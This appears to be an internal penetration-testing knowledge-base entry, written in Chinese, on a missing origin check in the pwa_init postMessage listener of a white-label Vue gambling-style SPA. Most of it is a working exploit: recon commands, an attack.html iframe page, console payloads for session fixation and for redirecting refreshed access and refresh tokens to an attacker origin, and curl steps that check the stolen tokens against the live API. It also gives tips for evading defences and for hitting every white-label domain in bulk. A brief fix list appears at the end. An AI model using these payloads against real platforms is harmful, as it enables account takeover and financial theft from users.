# tpl23 白标 SPA 的 pwa_init 入站消息零 origin 校验 → 会话固定 / 定向令牌外泄

> 目标形态：Vue3 + Pinia 白标 SPA（实测 666RS 白标 tpl23，租户 30005），前端 bundle 形如 `reward_bg_light.js` / `rbg_*.js`。
> **与 KB `cross-origin-iframe-postmessage-wildcard-token-password-thef`（id 1092）的关系**：那条讲**出站**——登录成功分支 `window.top.postMessage({action:'token'}, homeStore.pwaOrigin)` 且默认 `'*'`，受害者一登录就被窃。本条讲**入站**——`ListenerPwa` 收 `pwa_init` 消息不校验 `e.origin`，可被任意页面写状态：(a) 改写 `pwaOrigin`（把外泄通道定向到攻击者），(b) 直接覆写受害者 localStorage 会话（会话固定/登录 CSRF）。两者根因共享 `pwaOrigin` 变量，但利用原语不同；打同一目标时**两条都要测**。

---

## 1. 根因（一句话）

前端注册了 `pwa_init` 消息监听器，但判断条件里只有消息类型，没有发送方来源：

```js
// 等价代码，变量名以实际 bundle 为准（实测 rbg_8ie.js@582696）
window.addEventListener('message', (e) => {
  if (e.data && e.data.type === 'pwa_init') {     // ← 只判断 type，无 e.origin 校验
    homeStore.pwaOrigin = e.data.pwa_origin;      // 原语 1：改写广播目标 origin
    localStorage.setItem('accessToken',   e.data.token);          // 原语 2：写受害者 localStorage
    localStorage.setItem('refreshToken',  e.data.refresh_token);
    localStorage.setItem('userAccount',   e.data.user_account);
    // 实际实现按 localStorageOrCookie() 封装，但写入键与值同上
  }
});
```

平台自身的续期分支（实测 rbg_8ie.js@~929481）：

```js
// getUserInfo 返回 code=4（Access-Token expire）→ POST /api/user/refreshToken
// 成功后（code:1）：
window.top.postMessage({ action: 'token', token, refresh_token }, homeStore.pwaOrigin);
// localStorageOrCookie().set 每次写入也会镜像一条：
window.top.postMessage({ action: 'localStorage_set', key, value }, homeStore.pwaOrigin);
```

因此只要 `pwaOrigin` 被改成攻击者 origin，受害者之后**每一次正常续期**都会把新签发的 access/refresh token 主动推给攻击者。

## 2. 前置条件

1. 平台页未被 `X-Frame-Options` / CSP `frame-ancestors` 限制（实测无 XFO，可被任意第三方 origin iframe）；
2. 受害者浏览器在该平台 origin 已有登录态（localStorage `accessToken` / `refreshToken` / `userAccount`），或 access token 已过期但 refresh token 有效；
3. 攻击者页面能被受害者打开（任意 origin 即可，本机 `http://127.0.0.1:8899` 足够）；
4. 普通浏览器上下文（无痕/严格第三方存储模式下 iframe 内存储被分区，PoC 会假失败）。

## 3. 第 0 步：静态定位（零凭据）

```bash
# 3.1 能不能被嵌入
curl -sk --noproxy '*' -D - -o /dev/null 'https://<HOST>/' \
  | grep -iE 'x-frame-options|content-security-policy'
# 期望：无 X-Frame-Options；CSP 无 frame-ancestors

# 3.2 拉 bundle
curl -sk --noproxy '*' 'https://<HOST>/' -o idx.html
grep -oE '(src|href)="[^"]+\.js"' idx.html | sort -u
# 逐个下载后：

# 3.3 找入站监听器（本条核心）
grep -oE '.{100}pwa_init.{160}' *.js
grep -oE '.{100}ListenerPwa.{160}' *.js
# 判据：出现 e.data.type==='pwa_init' / data?.type==='pwa_init' 之类的比较，
#       同一判断块内 **没有** e.origin / event.origin 的比较 → 零校验成立

# 3.4 找出站投递点与默认值
grep -oE '.{100}(top|parent)\.postMessage.{160}' *.js
grep -oE '.{80}pwaOrigin.{120}' *.js
# 判据：postMessage 第二参数是 homeStore.pwaOrigin（或同类变量），默认值 '*' 或 `|| '*'`
```

## 4. 第 1 步：攻击页 attack.html

```html
<!doctype html>
<html><head><meta charset="utf-8"><title>poc</title></head>
<body>
<iframe id="fw" src="https://<HOST>/?loginType=0" width="430" height="860"></iframe>
<pre id="log"></pre>
<script>
window.__MSG = [];
const fw  = document.getElementById('fw');
const log = document.getElementById('log');
window.addEventListener('message', e => {
  // 只收 iframe 自己发来的，避免把扩展/其它 frame 的消息当战果
  const rec = {origin: e.origin, src_is_iframe: e.source === fw.contentWindow, data: e.data};
  window.__MSG.push(rec);
  log.textContent += JSON.stringify(rec) + '\n';
});
</script>
</body></html>
```

```bash
python -m http.server 8899
# 浏览器打开 http://127.0.0.1:8899/attack.html，在 iframe 里用测试账号正常登录
```

## 5. 第 2 步：会话固定（登录 CSRF）

前提：攻击者自己有一个账号 A（自控），已知 A 的 access/refresh token 与 userAccount。受害者账号 B 已在 iframe 内真实登录。

```js
// 顶层页控制台
f = document.getElementById('fw');
f.contentWindow.postMessage({
  type: 'pwa_init',
  pwa_origin: 'http://127.0.0.1:8899',
  token: '<A_ACCESS_TOKEN>',
  refresh_token: '<A_REFRESH_TOKEN>',
  user_account: '{"type":0,"phone":"<A_PHONE>","phone_prefix":"92","phonePwd":"<A_PASSWORD>"}'
}, '*');
```

观察：

| 阶段 | 观察点 | 期望 |
|---|---|---|
| 只投 `pwa_origin` | frame 内 `homeStore.pwaOrigin` | 由 `'*'` 变为 `http://127.0.0.1:8899`；localStorage 不变 |
| 再投完整凭据 | frame 内 `localStorage` | `accessToken` / `refreshToken` / `userAccount` 整组变成 A 的值 |
| reload iframe（`f.src = f.src`） | `homeStore.userInfo` / `getUserInfo()` | `user_id` = 攻击者 A 的 id，说明平台真正采信了被写入的会话 |

判定：受害者窗口此后以攻击者 A 的身份运行，后续充值/提现/绑定收款地址全部落到 A 名下 —— 这是**登录 CSRF/会话固定**，不需要受害者泄露任何凭据。

> 注意：`pwaOrigin` 在整页 reload 后会复位为 `'*'`，但被写入 localStorage 的凭据不会丢；所以“先注入会话 → 再 reload”是可用的，而“reload 后再等外泄”不行。

## 6. 第 3 步：定向令牌外泄（把受害者续期结果推给攻击者）

只注入 origin、不注入凭据：

```js
f.contentWindow.postMessage({type:'pwa_init', pwa_origin:'http://127.0.0.1:8899'}, '*');
```

然后在 frame 内制造一次正常续期（把 accessToken 置为无效，调一次 `getUserInfo`）：

```js
() => {
  const app = document.querySelector('#app').__vue_app__;
  const pinia = app.config.globalProperties.$pinia;
  for (const [, s] of pinia._s) { if (s && 'token' in s) s.token = 'invalid'; }
  localStorage.setItem('accessToken', 'invalid');
  for (const [, s] of pinia._s) {
    if (s && typeof s.getUserInfo === 'function') return s.getUserInfo();
  }
}
```

平台侧正常链路（不是攻击者构造的请求，是它自己的续期逻辑）：

```http
POST /api/user/getUserInfo   -> 200 {"code":4, "msg":"Access-Token expire"}
POST /api/user/refreshToken  {"refresh_token":"<受害者的 refresh>"}
                             -> 200 {"code":1,"data":{"access_token":"...","refresh_token":"..."}}
```

攻击者顶层收到：

```json
{"action":"localStorage_set","key":"accessToken","value":"<受害者的新 access>"}
{"action":"localStorage_set","key":"refreshToken","value":"<受害者的新 refresh>"}
{"action":"token","token":"<受害者的新 access>","refresh_token":"<受害者的新 refresh>"}
```

## 7. 第 4 步：验活 + 阴性对照（缺一不可）

```bash
# 正控：泄露出来的 access token 必须是活的
curl -sk --noproxy '*' -X POST 'https://<HOST>/api/user/getUserInfo' \
  -H 'Content-Type: application/json' -H 'Access-Token: <泄露的 access>' \
  -H 'Front-Host: <HOST>' -d '{}'
# 期望 200 {"code":1,"data":{"user_id":...,"phone":"...",...}}

# 再用泄露的 refresh 续一次
curl -sk --noproxy '*' -X POST 'https://<HOST>/api/user/refreshToken' \
  -H 'Content-Type: application/json' -H 'Front-Host: <HOST>' \
  -d '{"refresh_token":"<泄露的 refresh>"}'
# 期望 200 {"code":1,"data":{"access_token":"...","refresh_token":"..."}}
```

阴性对照（证明 `pwaOrigin` 真的门控消息投递，而不是“随便都能收到”）：

```js
f.contentWindow.postMessage({type:'pwa_init', pwa_origin:'https://example.invalid'}, '*');
// 重复同样的续期流程
```

期望：续期照常成功（frame 内 getUserInfo code:1），但攻击者顶层收到 **0 条** `token` / `localStorage_set`。

## 8. 判据汇总

| # | 观察点 | 通过判据 |
|---|---|---|
| 1 | 响应头 | 无 `X-Frame-Options`，CSP 无 `frame-ancestors` |
| 2 | bundle | 有 `pwa_init` 监听且判断块内无 `e.origin` 比较 |
| 3 | 原语 A | 跨源 `postMessage({type:'pwa_init',pwa_origin:...},'*')` 后 frame 内 `pwaOrigin` 改变 |
| 4 | 原语 B | 同一消息带 token/refresh_token/user_account 后，frame 内 localStorage 三条键被整组替换 |
| 5 | 采信 | reload 后 `homeStore.userInfo.user_id` == 攻击者账号 id，`getUserInfo` 调用成功 |
| 6 | 外泄 | 只改 origin 后触发续期，攻击者 origin 收到 `action=token` + 两条 `localStorage_set` |
| 7 | 活性 | 泄露 token 直接打 API 返回 `code:1` + 真实用户对象 |
| 8 | 阴性对照 | `pwa_origin=https://example.invalid` → 0 条 token/localStorage_set |

## 9. 常见失败原因

1. **整页 reload 才注入**：`pwaOrigin` 已复位成 `'*'`，看起来“注入没生效”。注入 + 触发续期必须在同一文档生命周期。
2. **只注入 `pwa_origin` 就断言会话固定**：那只会改广播目标，不会动 localStorage；会话固定必须同时带 `token/refresh_token/user_account`。
3. **用 python/curl 直接打 API 来“复现”**：完全不会触发前端消息，必须浏览器上下文里走完。
4. **无痕/严格第三方存储**：iframe 内站点存储被分区，登录态与 store 初始化都异常 → 换普通 context，必要时 `headless=False`。
5. **iframe 被拦**：XFO/CSP `frame-ancestors`、或站点改成分区 Cookie 方案；换同源子域/未加头路径再试，别硬打。
6. **只收到 `init_finish`**：消息通道通了但业务分支没跑到，先确认 iframe 内登录真的 `code:1`。
7. **续期没触发**：access token 还有效时平台不会走 refresh 分支；必须把它置无效（或等其自然过期）再调 `getUserInfo`。
8. **登录接口签名**：`phoneLogin` 若返回签名错误，按平台规则补 `ts` + `sign=md5(按 key 字典序拼 k=v& + 盐)`；`Host` / `Front-Host` 头缺失会命中错误租户。
9. **已修复版本**：监听器加了 `e.origin` 白名单，消息被静默丢弃，表现为第 3 步无变化。此时仍可回测 KB 1092 的出站通配投递是否独立存在。

## 10. 影响与升级路径

- **会话固定/登录 CSRF**：受害者后续充值、提现、绑定收款地址落到攻击者账号 —— 资金面直接受损。
- **令牌接管**：定向外泄拿到受害者 access/refresh，配合该平台「写接口只认 Access-Token、不校验对象归属」的既有问题（同任务已确认）等同账号接管。
- **持久化**：refresh token 可长期续期；若平台改密不撤销会话（见同平台 `zzpk-refresh-token-not-revoked-after-password-change`），窗口更长。
- **可放大面**：同 tpl23 模板的所有白标前端域共用同一份前端逻辑，逐个复测 `pwa_init` 监听器即可批量命中。

## 11. 修复建议

1. `message` 监听器必须校验 `e.origin` 在白名单内（且不要只做 `endsWith`/`includes` 这类可绕过判断）；
2. 不要把「接收到的 token / user_account」直接写进平台 origin 的 localStorage —— 会话只能由本域自己的登录/续期流程产生；
3. `postMessage` 的 targetOrigin 禁止 `'*'`，不允许被远程消息改写；
4. 补 `X-Frame-Options: DENY`（或 `SAMEORIGIN`）+ CSP `frame-ancestors 'self'`；
5. 关键操作（提现、改密、绑定收款）做二次确认/重新认证，使会话固定无法直接变现。

## 12. 关联条目

- KB `cross-origin-iframe-postmessage-wildcard-token-password-thef`（id 1092）：同平台**出站**通配投递，登录即窃 token。
- KB `zzpk-game-sso-otp-gettk-refresh-session-takeover`（id 1117）：同平台 SSO OTP 未认证兑换。
- KB `zzpk-refresh-token-not-revoked-after-password-change`（id 1122）：同平台改密不撤销会话。